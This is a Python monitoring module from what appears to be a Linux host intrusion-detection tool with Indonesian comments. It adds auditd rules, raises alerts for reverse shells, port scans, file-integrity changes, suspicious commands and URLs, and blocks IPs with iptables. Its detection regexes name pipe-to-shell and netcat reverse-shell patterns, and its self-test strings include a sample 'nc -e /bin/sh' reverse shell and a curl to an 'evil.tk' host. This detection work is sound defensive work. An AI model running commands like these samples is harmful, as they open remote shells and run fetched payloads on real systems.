"""
monitor.py — Scheduler kontinyu, aturan lanjutan, notifikasi & respons aktif.
Berjalan sebagai thread daemon agar deteksi mengalir meski UI tak dibuka:
  tick() = db.snapshot() (rule ringan) + rule berat (auditd, portscan, sudo,
           lonjakan koneksi) + kirim webhook untuk alert baru.

Aksi respons aktif (Layer 4) dipanggil dari API (/api/action) dan di-audit
ke tabel `actions`:
  kill  : terminate_proc(pid, name)  -> kill -9
  block : block_ip(ip)               -> iptables -A INPUT -s IP -j DROP
"""
import ipaddress
import json
import os
import re
import subprocess
import threading
import time
import urllib.request

import logcollector as lc
import db
import rules
import translations

_IPV4 = r"\d{1,3}(?:\.\d{1,3}){3}"
_EXE = re.compile(r'exe="([^"]+)"')


# ========== Helper parse ==========
def _host(peer):
    """Ambil host dari '1.2.3.4:5555' / '[::1]:port' / '*:*'."""
    if not peer or peer == "?":
        return "?"
    if peer.startswith("["):
        end = peer.find("]")
        return peer[1:end] if end > 1 else "?"
    if peer.count(":") == 1 and not peer.endswith(":"):
        return peer.split(":")[0]
    return peer


def _audit_available():
    return lc.have("ausearch") and os.path.isdir("/var/log/audit")


_RULES_FILE = "/etc/audit/rules.d/nightwatch.rules"

# execve/execveat (x86_64 59/322, aarch64 221/281). Tanpa rule ini auditd tak
# pernah menulis record EXECVE, sehingga argv selalu kosong dan deteksi
# command/URL (termasuk IoC domain) tak bisa mencocokkan apa pun.
_EXEC_RULES = ("-a always,exit -F arch=b64 -S execve -S execveat -F key=nw_exec\n"
               "-a always,exit -F arch=b32 -S execve -S execveat -F key=nw_exec\n")


def _persist_audit_rules(paths):
    """Tulis rule execve + watch ke rules.d agar bertahan lintas reboot (root)."""
    if os.geteuid() != 0 or not paths:
        return
    if not os.path.isdir(os.path.dirname(_RULES_FILE)):
        return
    try:
        with open(_RULES_FILE, "w") as f:
            f.write("# dikelola NightWatch — jangan edit manual\n")
            f.write(_EXEC_RULES)
            for p in paths:
                f.write(f"-w {p} -p wa -k nw_watch\n")
    except OSError as e:
        db.log_action("scheduler", "audit_rules", _RULES_FILE, f"gagal tulis: {e}")
        return
    if lc.have("augenrules"):
        lc.run(["augenrules", "--load"])


# ========== Notifikasi webhook (Slack / Discord / Telegram) ==========
def _send_webhook(text):
    url = db.setting("webhook_url", db.WEBHOOK_URL)
    if not url:
        return
    data = json.dumps({"text": text}).encode("utf-8")
    req = urllib.request.Request(url, data=data,
                                 headers={"Content-Type": "application/json"})
    try:
        urllib.request.urlopen(req, timeout=5).read()
    except Exception as e:  # gagal kirim jangan mematahkan loop
        db.log_action("web", "webhook", "send", f"gagal: {e}")


def notify_new_alerts():
    """Kirim webhook untuk setiap alert baru (id > terakhir terkirim)."""
    row = db._execute("SELECT value FROM meta WHERE key='last_notified_id'")
    last = int(row[0][0]) if row else 0
    rows = db._execute(
        "SELECT id,severity,rule,message FROM alerts WHERE id>? ORDER BY id",
        (last,),
    )
    for rid, sev, rule, msg in rows:
        _send_webhook(f"[{sev.upper()}] {msg} (rule: {rule})")
        last = rid
    if rows:
        db._execute(
            "INSERT OR REPLACE INTO meta(key,value) VALUES('last_notified_id',?)",
            (str(last),),
        )

# ========== Aturan lanjutan ==========
def check_file_access():
    """Delta file-access via auditd (data sensitif diubah/di-access)."""
    if not _audit_available():
        return
    paths = [p.strip() for p in db.setting("auditd_watch_path", db.AUDITD_WATCH_PATH).split(",") if p.strip()]
    if not paths:
        return
    # pasang rule auditd sekali (runtime), ingat di meta
    row = db._execute("SELECT value FROM meta WHERE key='audit_watchers'")
    done = set(json.loads(row[0][0])) if row else set()
    for p in paths:
        if p in done:
            continue
        existing = " ".join(lc.run(["auditctl", "-l"], use_sudo=True))
        if f"-w {p}" in existing:
            done.add(p)
            continue
        out = lc.run(["auditctl", "-w", p, "-p", "wa", "-k", "nw_watch"],
                     use_sudo=True)
        if not out:  # sukses = tidak ada output
            done.add(p)
    db._execute("INSERT OR REPLACE INTO meta(key,value) VALUES('audit_watchers',?)",
                (json.dumps(sorted(done)),))
    cur_paths = ",".join(sorted(done))
    prow = db._execute("SELECT value FROM meta WHERE key='audit_rules_paths'")
    if cur_paths and (not prow or prow[0][0] != cur_paths):
        _persist_audit_rules(sorted(done))
        db._execute("INSERT OR REPLACE INTO meta(key,value) VALUES('audit_rules_paths',?)",
                    (cur_paths,))
    if not done:
        return
    lines = lc.run(["ausearch", "-k", "nw_watch", "-ts", "today"], use_sudo=True)
    count = len(lines)
    base = db._execute("SELECT value FROM meta WHERE key='audit_watch_count'")
    prev = int(base[0][0]) if base else None
    db._execute("INSERT OR REPLACE INTO meta(key,value) VALUES('audit_watch_count',?)",
                (str(count),))
    if prev is None or count <= prev:  # baseline pertama, atau tak ada pertumbuhan
        return
    exes = sorted({m.group(1) for line in lines[-20:] for m in [_EXE.search(line)]
                   if m})
    db.add_alert("medium", "file_access",
                 translations.fmt("alert_file_access", n=count - prev,
                                  paths=", ".join(paths[:3])),
                 "exe: " + ", ".join(exes or ["?"]))


def check_execve_suspicious(events=None):
    """Eksekusi binary dari direktori serba-bisa (/tmp, /dev/shm, /var/tmp)."""
    if events is None:
        if not _audit_available():
            return
        events = lc.exec_events("recent")
    allowed = rules.load_allowlist()["procs"]
    susp = [e for e in events
            if e.get("exe") and re.match(r"^/(?:tmp|dev/shm|var/tmp|run)/", e["exe"])
            and e.get("comm") not in allowed]
    if not susp:
        return
    detail = "; ".join(f"{e['exe']} {e['argv']}".strip() for e in susp[:5])
    db.add_alert("high", "execve_suspicious",
                 translations.fmt("alert_execve", n=len(susp)), detail)


_last_fim = 0.0


def check_file_integrity():
    """Bandingkan hash file vs baseline pada interval FIM -> alert bila berubah."""
    global _last_fim
    now = time.monotonic()
    if now - _last_fim < db.setting_int("fim_interval", db.FIM_INTERVAL):
        return
    _last_fim = now
    paths = [p.strip() for p in db.setting("fim_paths", db.FIM_PATHS).split(",") if p.strip()]
    if not paths:
        return
    changes = db.fim_check(paths)
    allow = rules.load_allowlist()
    changes = [c for c in changes if not any(rx.search(c[1]) for rx in allow["paths"])]
    if changes:
        detail = "; ".join(f"{c}:{p}" for c, p, _ in changes[:8])
        db.add_alert("high", "file_integrity",
                     translations.fmt("alert_fim", n=len(changes)), detail)


def check_portscan():
    """IP yang tersambung ke > PORTSCAN_MAXPORTS port lokal kita -> suspek scan."""
    net = lc.network()
    allowed = rules.load_allowlist()["ips"]
    counts = {}
    for r in db._parse(net.get("established") or []):
        home = _host(r["peer"])
        if home in ("?", "*", "0.0.0.0") or home in allowed:
            continue
        counts.setdefault(home, set()).add(r["local"])
    suspects = {h: ps for h, ps in counts.items() if len(ps) > db.PORTSCAN_MAXPORTS}
    for h, ps in list(suspects.items()):
        db.add_alert("high", "portscan",
                     translations.fmt("alert_portscan", ip=h, n=len(ps)),
                     translations.fmt("detail_local_ports",
                                      ports=", ".join(sorted(ps)[:10])))


def check_sudo_burst():
    if not lc.have("journalctl"):
        return
    out = lc.run(["journalctl", "--since", db.SUDO_WINDOW, "-g", "sudo:",
                  "--no-pager", "-n", "2000"])
    sudo = [l for l in out if "sudo:" in l]
    if len(sudo) >= db.SUDO_THRESHOLD:
        cmds = sorted({re.search(r"(sudo:.+)$", l).group(1) for l in sudo
                       if re.search(r"(sudo:.+)$", l)})[:5]
        db.add_alert("medium", "sudo_burst",
                     translations.fmt("alert_sudo_burst", n=len(sudo),
                                      window=db.SUDO_WINDOW),
                     "; ".join(cmds) if cmds else None)


def check_conn_spike():
    """Per-IP: jendela kini vs rata-rata harian -> alert bila >> baseline."""
    cur = {}
    allowed = rules.load_allowlist()["ips"]
    rows = db._execute(
        "SELECT peer FROM network_events WHERE ts >= datetime('now','localtime',?)",
        (f"-{db.BASELINE_MINS} minutes",),
    )
    for (peer,) in rows:
        h = _host(peer)
        if h in ("?", "*", "0.0.0.0") or h in allowed:
            continue
        cur[h] = cur.get(h, 0) + 1
    if not cur:
        return
    for h, cnt in list(cur.items()):
        avg = db._execute(
            "SELECT COUNT(*)/? FROM network_events WHERE peer LIKE ?",
            (db.EVENT_RETENTION_DAYS, f"{h}:%"),
        )[0][0]
        if avg and cnt >= avg * db.BASELINE_FACTOR and cnt >= 10:
            db.add_alert("medium", "conn_spike",
                         translations.fmt("alert_conn_spike", ip=h, n=cnt,
                                          mins=db.BASELINE_MINS, avg=int(avg)))


# ========== Reverse shell & aturan eksternal ==========
_SHELL_RE = re.compile(r"(?:^|/)(sh|bash|dash|zsh|nc|ncat|socat|python\d?|perl|php|ruby)$")
_LOOPBACK = ("127.", "::1", "localhost")


def _is_external(peer):
    h = _host(peer)
    return h not in ("?", "*", "0.0.0.0") and not h.startswith(_LOOPBACK)


def check_reverse_shell():
    """Shell/net-tool yang punya koneksi keluar = indikasi reverse shell."""
    shells = {e["pid"]: e for e in db.recent_exec_events(15)
              if e.get("pid") and _SHELL_RE.search(e.get("exe") or e.get("comm") or "")}
    if not shells:
        return
    for c in db.recent_connections_since(15):
        if c.get("pid") in shells and _is_external(c["peer"]):
            e = shells[c["pid"]]
            db.add_alert("high", "reverse_shell",
                         translations.fmt("alert_reverse_shell",
                                          proc=e.get("comm") or e.get("exe") or "?",
                                          peer=c["peer"]),
                         f"{e.get('exe')} {e.get('argv')} -> {c['peer']}")


def _rule_source(src, minutes):
    if src == "exec":
        return [f"{e.get('exe','')} {e.get('argv','')}".strip()
                for e in db.recent_exec_events(minutes)]
    if src == "network":
        return [f"{c.get('proc','')} {c.get('local','')} {c.get('peer','')}".strip()
                for c in db.recent_connections_since(minutes)]
    if src == "journal":
        return lc.run(["journalctl", "--since", f"-{minutes} min",
                       "--no-pager", "-n", "1000"])
    return []


def check_external_rules():
    """Evaluasi rule dari berkas eksternal (rules.json / rules.yml)."""
    defined = rules.load_rules()
    if not defined:
        return
    allow = rules.load_allowlist()
    cache = {}
    for r in defined:
        if not r.get("name") or r.get("name") in allow["rules"]:
            continue
        window = int(r.get("window", 15))
        key = (r.get("source"), window)
        if key not in cache:
            cache[key] = _rule_source(r.get("source"), window)
        hits = [v for v in cache[key] if rules.matches(r, v)]
        if len(hits) >= int(r.get("threshold", 1)):
            db.add_alert(r.get("severity", "medium"), r["name"],
                         r.get("message") or r["name"],
                         "; ".join(sorted(set(hits))[:5]))


# ========== Command & URL mencurigakan ==========
_URL_RE = re.compile(r"(?i)\bhttps?://([^\s/\"'<>]+)")
_SUSPECT_TLD = (".tk", ".ml", ".ga", ".cf", ".gq", ".top", ".xyz", ".click",
                ".work", ".rest", ".onion")

# (pola pada argv, label, severity) — urut dari paling berbahaya
_CMD_PATTERNS = [
    (re.compile(r"(?i)\|\s*(?:ba|da|z|k)?sh\b"), "pipe ke shell", "high"),
    (re.compile(r"(?i)\b(?:base64|xxd)\b[^|]*\|\s*(?:ba|z)?sh"), "decode lalu eksekusi", "high"),
    (re.compile(r"(?i)\bnc(?:at)?\b[^\n]*\s-e\b"), "netcat -e (reverse shell)", "high"),
    (re.compile(r"(?i)\b(?:curl|wget)\b[^\n]*\|\s*(?:ba|z)?sh"), "download lalu eksekusi", "high"),
    (re.compile(r"(?i)\b(?:curl|wget)\b[^\n]*\s(?:-o|--output|-O)\s*\S*(?:/tmp|/dev/shm|/var/tmp|/run)/"),
     "download ke dir temporer", "medium"),
    (re.compile(r"(?i)\bchmod\s+[0-7]*x[0-7]*\b[^\n]*/tmp/"), "chmod +x di /tmp", "medium"),
    (re.compile(r"(?i)\b(?:wget|curl)\b[^\n]*\s(?:-k|--no-check-certificate|--insecure)\b"),
     "abaikan verifikasi TLS", "low"),
]


def _dga_like(host):
    """Domain panjang dengan banyak digit / sedikit vokal -> indikasi DGA."""
    label = host.split(".")[0]
    if len(label) < 12:
        return False
    digits = sum(c.isdigit() for c in label)
    vowels = sum(c in "aeiou" for c in label)
    return digits / len(label) > 0.25 or vowels / len(label) < 0.15


_RANK = {"high": 3, "medium": 2, "low": 1}


def check_suspicious_command():
    """Command tak biasa dari argv: pipe ke shell, download payload, eksekusi di /tmp.

    Ambil yang paling berbahaya dalam jendela; cooldown add_alert meredam sisanya.
    """
    allow = rules.load_allowlist()["procs"]
    best = None
    for e in db.recent_exec_events(15):
        if (e.get("comm") or "") in allow:
            continue
        argv = (e.get("argv") or "").strip()
        if not argv:
            continue
        for rx, label, sev in _CMD_PATTERNS:
            if rx.search(argv):
                if best is None or _RANK[sev] > best[0]:
                    best = (_RANK[sev], sev, label, f"{e.get('comm')}: {argv[:300]}")
                break
    if best:
        _, sev, label, detail = best
        db.add_alert(sev, "suspicious_command",
                     translations.fmt("alert_suspicious_cmd", label=label), detail)


def check_suspicious_url():
    """URL mencurigakan di argv: cocok IoC, IP mentah, TLD abuse, atau domain acak (DGA)."""
    iocs = rules.load_iocs()
    best = None
    for e in db.recent_exec_events(15):
        argv = e.get("argv") or ""
        for raw in _URL_RE.findall(argv):
            host = raw.split("@")[-1].split(":")[0].lower()
            if not host:
                continue
            if host in iocs["domains"] or any(rx.search(host) for rx in iocs["regex"]):
                rank, sev, reason = 4, "high", "cocok threat-intel"
            elif _valid_ip(host):
                rank, sev, reason = 3, "high", "URL memakai IP mentah"
            elif host.endswith(_SUSPECT_TLD):
                rank, sev, reason = 2, "medium", "TLD berisiko tinggi"
            elif _dga_like(host):
                rank, sev, reason = 1, "medium", "domain tampak acak (DGA)"
            else:
                continue
            if best is None or rank > best[0]:
                best = (rank, sev, host, reason, f"{e.get('comm')}: {argv[:300]}")
    if best:
        _, sev, host, reason, detail = best
        db.add_alert(sev, "suspicious_url",
                     translations.fmt("alert_suspicious_url", host=host, reason=reason), detail)


def check_ioc_connection():
    """Koneksi keluar ke IP yang ada di daftar threat-intel lokal."""
    ips = rules.load_iocs()["ips"]
    if not ips:
        return
    allowed = rules.load_allowlist()["ips"]
    for c in db.recent_connections_since(15):
        h = _host(c["peer"])
        if h in allowed:
            continue
        if h in ips:
            db.add_alert("high", "ioc_connection",
                         translations.fmt("alert_ioc_conn", ip=h, proc=c.get("proc") or "?"),
                         f"{c.get('proc')} -> {c['peer']}")
            return


# ========== Respons aktif ==========
_BLOCK_CHAIN = "NW_BLOCK"


def _valid_ip(ip):
    try:
        ipaddress.ip_address(ip)
        return True
    except (ValueError, TypeError):
        return False


def _iptables_rc(*args):
    """Jalankan iptables, kembalikan exit code (0 = sukses)."""
    cmd = ["iptables", *args]
    if os.geteuid() != 0:
        cmd = ["sudo", "-n"] + cmd
    try:
        return subprocess.run(cmd, capture_output=True, text=True,
                              timeout=10).returncode
    except Exception:
        return 1


def terminate_proc(pid, name="?"):
    try:
        pid = int(pid)
    except (TypeError, ValueError):
        pid = -1
    if pid <= 1:                    # 0/1/negatif = init/self, tolak
        result = "pid tidak valid"
    else:
        out = lc.run(["kill", "-9", str(pid)], use_sudo=True)
        result = "ok" if not out else "; ".join(out)
    db.log_action("web", "kill_9", f"{name}({pid})", result)
    return result


def block_ip(ip):
    """Tambah DROP ke chain NW_BLOCK agar tidak mengacak rule iptables lain."""
    if not _valid_ip(ip):
        result = "IP tidak valid"
    elif ip in rules.load_allowlist()["ips"]:
        result = "IP di allowlist (ditolak)"
    elif not lc.have("iptables"):
        result = "iptables tidak tersedia"
    else:
        _iptables_rc("-N", _BLOCK_CHAIN)                        # buat bila belum ada
        if _iptables_rc("-C", "INPUT", "-j", _BLOCK_CHAIN) != 0:
            _iptables_rc("-A", "INPUT", "-j", _BLOCK_CHAIN)     # sambungkan sekali
        result = "ok" if _iptables_rc("-I", _BLOCK_CHAIN, "1", "-s", ip,
                                      "-j", "DROP") == 0 else "gagal"
    db.log_action("web", "block_ip", ip, result)
    return result


def unblock_ip(ip):
    if not _valid_ip(ip):
        result = "IP tidak valid"
    elif not lc.have("iptables"):
        result = "iptables tidak tersedia"
    else:
        result = "ok" if _iptables_rc("-D", _BLOCK_CHAIN, "-s", ip,
                                      "-j", "DROP") == 0 else "rule tidak ditemukan"
    db.log_action("web", "unblock_ip", ip, result)
    return result


def dispatch(action, payload):
    """Titik masuk /api/action. Hanya izinkan action yang dikenal."""
    a = action
    if a == "kill":
        return {"result": terminate_proc(payload.get("pid"),
                                         payload.get("name", "?"))}
    if a == "block":
        return {"result": block_ip(payload.get("ip"))}
    if a == "unblock":
        return {"result": unblock_ip(payload.get("ip"))}
    return {"result": f"action tidak dikenal: {a}"}


# ========== Event stream (audit.log) ==========
_AUDIT_LOG = "/var/log/audit/audit.log"
_stream_on = False


def _stream_execve(stop_evt):
    """Tail audit.log dan ingest execve real-time (mengganti poll ausearch)."""
    proc = subprocess.Popen(["tail", "-n", "0", "-F", _AUDIT_LOG],
                            stdout=subprocess.PIPE, stderr=subprocess.DEVNULL,
                            text=True)
    buf, last = [], time.monotonic()
    try:
        for line in proc.stdout:
            buf.append(line.rstrip("\n"))
            if buf and time.monotonic() - last >= 1.0:
                fresh = db.ingest_exec_events(lc._parse_execve(buf))
                check_execve_suspicious(fresh)
                buf, last = [], time.monotonic()
            if stop_evt.is_set():
                break
    except Exception as e:
        db.log_action("scheduler", "exec_stream", _AUDIT_LOG, f"berhenti: {e}")
    finally:
        proc.terminate()


def start_stream():
    """Aktifkan ingest execve event-driven bila audit.log bisa dibaca."""
    global _stream_on
    if _stream_on or db.setting("stream", os.environ.get("NW_STREAM", "1")) == "0":
        return False
    if not lc.have("tail") or not os.access(_AUDIT_LOG, os.R_OK):
        return False
    _stream_on = True
    threading.Thread(target=_stream_execve, args=(threading.Event(),),
                     daemon=True).start()
    return True


# ========== Scheduler ==========
_sched_on = False


def tick():
    db.snapshot()           # rule ringan (network, ssh, failed_services)
    check_file_access()
    if _audit_available() and not _stream_on:
        fresh = db.ingest_exec_events(lc.exec_events("recent"))
        check_execve_suspicious(fresh)
    check_reverse_shell()
    check_file_integrity()
    check_portscan()
    check_sudo_burst()
    check_conn_spike()
    check_external_rules()
    check_suspicious_command()
    check_suspicious_url()
    check_ioc_connection()
    notify_new_alerts()


def _loop():
    while True:
        try:
            tick()
        except Exception:
            pass
        time.sleep(max(5, db.setting_int("sched_seconds", db.SCHED_SECONDS)))


def start():
    global _sched_on
    if _sched_on or os.environ.get("NW_SCHEDULER", "1") == "0":
        return
    _sched_on = True
    threading.Thread(target=_loop, daemon=True).start()
    start_stream()


def run_forever():
    """Mode daemon (NW_ROLE=collector): jalankan loop di thread utama."""
    start()
    _loop()


if __name__ == "__main__":
    assert _dga_like("a1b2c3d4e5f6g7h8.top"), "DGA panjang+digit harus kena"
    assert not _dga_like("www.google.com"), "domain normal tidak boleh kena"
    assert _CMD_PATTERNS[0][0].search("echo x | bash"), "pipe ke shell"
    assert _CMD_PATTERNS[2][0].search("nc -e /bin/sh 1.2.3.4 4444"), "netcat -e"
    assert not _CMD_PATTERNS[0][0].search("ls -la"), "command biasa"
    raw = _URL_RE.findall("curl http://user:pw@evil.tk:8080/a")[0]
    assert raw.split("@")[-1].split(":")[0] == "evil.tk", "ekstraksi host"
    assert _valid_ip("203.0.113.9") and not _valid_ip("evil.tk")
    print("[ok] monitor.py heuristik command/url valid")

    # allowlist `ips` meredam alert network (ioc_connection) — cek dua arah
    import tempfile
    d = tempfile.mkdtemp()
    db.DB_PATH = os.path.join(d, "t.db")
    rules.DEFAULT_IOC = os.path.join(d, "iocs.json")
    rules.DEFAULT_ALLOW = os.path.join(d, "allowlist.json")
    with open(rules.DEFAULT_IOC, "w") as f:
        json.dump({"ips": ["203.0.113.9"]}, f)
    with open(rules.DEFAULT_ALLOW, "w") as f:
        json.dump({"ips": ["203.0.113.9"]}, f)
    rules._ioc_cache = rules._allow_cache = (None, None)
    db.init()
    db._execute("INSERT INTO network_events(ts,kind,proto,state,local,peer,proc,pid) "
                "VALUES(?,?,?,?,?,?,?,?)",
                (db._now(), "conn", "tcp", "ESTAB", "10.0.0.1:5000",
                 "203.0.113.9:443", "curl", 7))
    check_ioc_connection()
    assert db._execute("SELECT COUNT(*) FROM alerts")[0][0] == 0, \
        "IP di allowlist tidak boleh memicu ioc_connection"
    with open(rules.DEFAULT_ALLOW, "w") as f:
        json.dump({}, f)
    rules._allow_cache = (None, None)
    check_ioc_connection()
    assert db._execute("SELECT COUNT(*) FROM alerts")[0][0] == 1, \
        "tanpa allowlist IP itu harus memicu alert"
    print("[ok] monitor.py allowlist ips meredam alert network")

